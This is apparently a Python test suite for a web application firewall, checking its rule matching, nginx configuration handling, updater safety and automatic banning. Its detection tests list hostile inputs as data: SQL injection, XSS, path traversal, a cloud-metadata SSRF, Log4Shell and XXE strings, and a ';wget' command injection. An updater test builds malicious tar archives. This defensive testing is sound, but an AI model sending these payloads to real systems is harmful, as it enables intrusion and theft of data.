import io,json,tarfile,tempfile,time,unittest
from pathlib import Path
from unittest import mock
from subprocess import CompletedProcess
from nitro import nitrocrs,wafconfig,security_updates
from nitro.webui import jails,events
from nitro.webui.store import Store

class CRSTests(unittest.TestCase):
 def test_encoded_and_body_attacks(self):
  attacks=['/search?q=1%20union%20select%20password%20from%20users','/view?x=%253Cscript%253Ealert(1)%253C/script%253E',
  '/?file=../../../../etc/passwd','{"url":"http://169.254.169.254/latest/meta-data"}',
  '{"username":{"$ne":null}}','/?x=%24%7Bjndi%3Aldap%3A%2F%2Ftest%7D',
  '{{7*7}}','<!ENTITY x SYSTEM "file:///etc/passwd">','/?cmd=;wget http://example.com/a',
  '/?data=java.lang.Runtime.getRuntime().exec("id")']
  for value in attacks:self.assertTrue(nitrocrs.inspect(value)['block'],value)
 def test_benign_search_api_and_documentation(self):
  for value in ['/docs?q=java.lang.ProcessBuilder','/profile?role=user','/search?q=hello;world','/api?url=https://example.com','{"name":"Alice & Bob","tags":["red","blue"]}','/docs/crs?filter=select a topic','/api?redirect=https://example.com','/search?q=normal+words']:
   self.assertFalse(nitrocrs.inspect(value)['block'],value)
 def test_rule_ids_and_coverage(self):
  ids=[x[0] for x in nitrocrs.RULES];self.assertEqual(len(ids),len(set(ids)));self.assertIn('bWAPP',nitrocrs.coverage()['labs'])
  self.assertIn('9921999',nitrocrs.modsecurity_rules());self.assertEqual(nitrocrs.suricata_rules().count('sid:'),2*len(ids))
  import re
  existing=set()
  for p in (Path('config/sensors/nitro.rules'),Path('config/sensors/nitro-ips.rules')):existing.update(int(x) for x in re.findall(r'sid:(\d+)',p.read_text()))
  self.assertFalse(existing.intersection({r[0]+offset for r in nitrocrs.RULES for offset in (0,100)}))
 def test_nginx_comments_and_quoted_braces_preserve_blocks(self):
  from nitro import nginx
  text='server {\n listen 80;\n}\nserver {\n # unmatched comment {\n modsecurity_rules \'SecRule ARGS "@rx \x7b" "id:1,deny"\';\n listen 443;\n}\n'
  self.assertEqual(len(nginx._servers(text,'fixture')),2)
 def test_policy_is_compiled_not_an_invalid_native_directive(self):
  with tempfile.TemporaryDirectory() as d:
   p=Path(d)/'policy';p.write_text('nitroengine = on\n');self.assertEqual(wafconfig.policy_mode(p),'on')
   p.write_text('nitroengine = on\nnitroengine = off\n')
   with self.assertRaises(ValueError):wafconfig.policy_mode(p)
 def test_existing_crs_and_routes_survive_engine_toggle(self):
  with tempfile.TemporaryDirectory() as d:
   root=Path(d)/'waf';root.mkdir();(root/'nitro-crs.conf').write_text('')
   site=Path(d)/'site.conf';site.write_text('server {\n listen 80;\n modsecurity on;\n modsecurity_rules_file /etc/site-crs.conf;\n location / { proxy_pass http://127.0.0.1:8000; }\n}\n')
   r=wafconfig.apply_nginx(site,0,True,root,False,False);self.assertTrue(r['existing_crs_preserved'])
   self.assertIn('modsecurity_rules_file /etc/site-crs.conf;',site.read_text());self.assertIn('proxy_pass',site.read_text())
   wafconfig.apply_nginx(site,0,False,root,False,False);self.assertIn('off.conf',site.read_text());self.assertIn('proxy_pass',site.read_text())
 def test_failed_validation_restores_site_exactly(self):
  with tempfile.TemporaryDirectory() as d:
   p=Path(d)/'site';original='server {\n listen 80;\n}\n';p.write_text(original)
   with mock.patch('nitro.wafconfig.subprocess.run',return_value=CompletedProcess([],1,'','invalid')):
    with self.assertRaises(RuntimeError):wafconfig.apply_nginx(p,0,True,Path(d)/'waf',True,False)
   self.assertEqual(p.read_text(),original)
 def test_reapply_validates_and_restores_changed_fragment(self):
  with tempfile.TemporaryDirectory() as d:
   site=Path(d)/'site';site.write_text('server {\n listen 80;\n}\n');root=Path(d)/'waf'
   result=wafconfig.apply_nginx(site,0,True,root,False,False)
   fragment=Path(result['fragment']);fragment.write_text('# previous active policy\n')
   original=site.read_text()
   with mock.patch('nitro.wafconfig.subprocess.run',return_value=CompletedProcess([],1,'','invalid')) as check:
    with self.assertRaises(RuntimeError):wafconfig.apply_nginx(site,0,True,root,True,False)
   self.assertTrue(check.called);self.assertEqual(site.read_text(),original)
   self.assertEqual(fragment.read_text(),'# previous active policy\n')
 def test_check_only_never_runs_network_rule_installer(self):
  with tempfile.TemporaryDirectory() as d, mock.patch.object(security_updates,'BASE',Path(d)),mock.patch.object(security_updates,'fetch',return_value=json.dumps({'tag_name':'v1.0.0','html_url':'https://github.com/test'}).encode()),mock.patch.object(security_updates.subprocess,'run') as run:
   result=security_updates.update(False)
   self.assertTrue(result['ok']);run.assert_not_called()
 def test_updater_rejects_traversal_and_symlinks(self):
  for name,link in [('repo/rules/../../evil',False),('repo/rules/link',True)]:
   buf=io.BytesIO()
   with tarfile.open(fileobj=buf,mode='w:gz') as a:
    item=tarfile.TarInfo(name)
    if link:item.type=tarfile.SYMTYPE;item.linkname='/etc/passwd';a.addfile(item)
    else:item.size=1;a.addfile(item,io.BytesIO(b'x'))
   with tempfile.TemporaryDirectory() as d:
    with self.assertRaises(ValueError):security_updates.unpack_crs(buf.getvalue(),d)

class BehaviourTests(unittest.TestCase):
 def test_distinct_scan_bans_and_repeated_same_404_does_not(self):
  with tempfile.TemporaryDirectory() as d:
   with Store(Path(d)/'db') as s:
    s.set_setting('agent_mode','auto');s.set_setting('dry_run','0');jails.initialize(s)
    with mock.patch('nitro.webui.firewall.guard_reasons',return_value=[]),mock.patch('nitro.webui.firewall.block',return_value={'ok':True,'applied':True}) as block:
     for i in range(30):s.add_event({'epoch':time.time(),'ip':'8.8.4.4','source':'nginx','path':'/same','status':404,'raw':f'same{i}'})
     s.commit();jails.cycle(s);block.assert_not_called()
     for i in range(30):s.add_event({'epoch':time.time(),'ip':'9.9.9.9','source':'nginx','path':'/probe/'+str(i),'status':404,'raw':f'distinct{i}'})
     s.commit();jails.cycle(s);self.assertTrue(block.called);self.assertIn('nitro-scan',block.call_args.args[2]);self.assertEqual(block.call_args.args[3],90*24*60)
 def test_high_confidence_waf_denial_has_timed_response(self):
  with tempfile.TemporaryDirectory() as d:
   with Store(Path(d)/'db') as s:
    s.set_setting('agent_mode','auto');s.set_setting('dry_run','0');jails.initialize(s)
    with mock.patch('nitro.webui.firewall.guard_reasons',return_value=[]),mock.patch('nitro.webui.firewall.block',return_value={'ok':True,'applied':True}) as block:
     s.add_event({'epoch':time.time(),'ip':'8.8.4.4','source':'modsecurity','enforcement':'block','raw':'denied','rule_ref':'9921999'});s.commit();jails.cycle(s)
     self.assertTrue(block.called);self.assertEqual(block.call_args.args[3],129600)
 def test_delayed_waf_denial_still_creates_default_firewall_ban(self):
  with tempfile.TemporaryDirectory() as d:
   with Store(Path(d)/'db') as s:
    s.set_setting('agent_mode','auto');s.set_setting('dry_run','0');jails.initialize(s)
    with mock.patch('nitro.webui.firewall.guard_reasons',return_value=[]),mock.patch('nitro.webui.firewall.block',return_value={'ok':True,'applied':True}) as block:
     s.add_event({'epoch':time.time()-3600,'ip':'8.8.4.4','source':'modsecurity','enforcement':'block','raw':'delayed-denial','rule_ref':'949110'});s.commit();jails.cycle(s)
     self.assertTrue(block.called);self.assertEqual(block.call_args.args[3],90*24*60);self.assertIn('NitroWAF',block.call_args.args[2])
 def test_very_old_waf_denial_is_not_replayed(self):
  with tempfile.TemporaryDirectory() as d:
   with Store(Path(d)/'db') as s:
    s.set_setting('agent_mode','auto');s.set_setting('dry_run','0');jails.initialize(s)
    with mock.patch('nitro.webui.firewall.guard_reasons',return_value=[]),mock.patch('nitro.webui.firewall.block',return_value={'ok':True,'applied':True}) as block:
     s.add_event({'epoch':time.time()-2*86400,'ip':'8.8.4.4','source':'modsecurity','enforcement':'block','raw':'ancient-denial','rule_ref':'949110'});s.commit();jails.cycle(s)
     block.assert_not_called()
